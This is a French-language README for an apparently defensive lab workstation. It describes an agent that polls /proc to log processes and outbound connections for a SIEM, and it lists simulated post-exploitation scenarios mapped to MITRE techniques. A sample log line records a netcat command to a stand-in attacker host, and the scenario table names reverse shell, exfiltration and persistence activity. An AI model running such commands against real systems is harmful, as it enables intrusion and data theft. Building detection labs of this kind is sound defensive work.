# Poste observé (`poste_default`)

Poste de travail Linux ordinaire, supposé déjà compromis. Il sert à produire de
la matière de télémétrie hôte pour le SIEM : exécution de processus et
connexions sortantes, là où les cibles SSH et web ne donnent que des logs
d'authentification et d'accès.

## L'agent

Un agent léger (`agent.py`) tourne comme processus principal du conteneur. Il
sonde `/proc` et écrit une ligne JSON par évènement dans
`/var/log/lab/poste/agent.jsonl` (vu par le SIEM sous `/var/log/lab/`, voir
`contracts/lab.md`). La logique pure (diff de processus, lecture de
`/proc/net/tcp`) vit dans `lib/poste_agent.py` et `lib/host_telemetry.py`, et
elle est testée ; l'agent n'ajoute que la lecture réelle de `/proc` et la
boucle de sondage, vérifiées par `tests/integration_test.sh`.

L'agent sonde toutes les 0,2 s. Un processus ou une connexion très bref peut lui
échapper (limite assumée d'un agent par sondage, comme un EDR léger) : les
connexions HTTP courtes (beacon, téléchargement) ne laissent pas toujours de
`outbound_conn`, mais le processus qui les lance, lui, est toujours journalisé.

## Format de `agent.jsonl` (proposition du labo)

Une ligne JSON par évènement. Les types reprennent le vocabulaire proposé pour
le SIEM dans `A-DECIDER.md` (3.3). Le format exact de cette ligne reste à
confirmer avec le domaine A (ingestion/parsers) avant qu'un collecteur ne la
lise : voir la question 7.3 d'`A-DECIDER.md`. `contracts/lab.md` n'est pas
modifié tant que ce n'est pas tranché à trois.

Champs communs : `type`, `timestamp_ms` (epoch ms UTC), `host`.

Processus (`new_process`) :

```json
{"type":"new_process","timestamp_ms":1760000000000,"host":"cible-poste","pid":4242,"ppid":1,"user":"victime","exe":"/bin/nc","cmdline":"nc attaquant 4444 -w 3"}
```

Connexion sortante (`outbound_conn`) :

```json
{"type":"outbound_conn","timestamp_ms":1760000000500,"host":"cible-poste","pid":4242,"proc":"nc","dest_ip":"10.10.0.66","dest_port":4444,"proto":"tcp"}
```

## Scénarios de post-exploitation

Lancés sur le poste (`runs_on: cible-poste`), ils simulent l'activité d'un
attaquant qui a déjà un pied sur la machine. Bénins et confinés au réseau isolé :
ils n'atteignent jamais que la machine attaquante, qui écoute via `attacker/sink.py`.

| Scénario | MITRE | Produit |
|---|---|---|
| `host_recon` | T1082 | `new_process` (id, uname, cat /etc/passwd…) |
| `suspicious_download` | T1105 | `new_process` (curl, chmod) |
| `reverse_shell` | T1059.004 | `outbound_conn` vers l'attaquant (nc) |
| `c2_beacon` | T1071.001 | `outbound_conn` répétées (beaconing HTTP) |
| `data_exfil` | T1048.003 | `outbound_conn` (nc, fausse archive) |
| `persistence_cron` | T1053.003 | `new_process` (crontab) |

Les scripts sont dans `postex/`. Chaque faux mot de passe est factice et réservé
au labo.
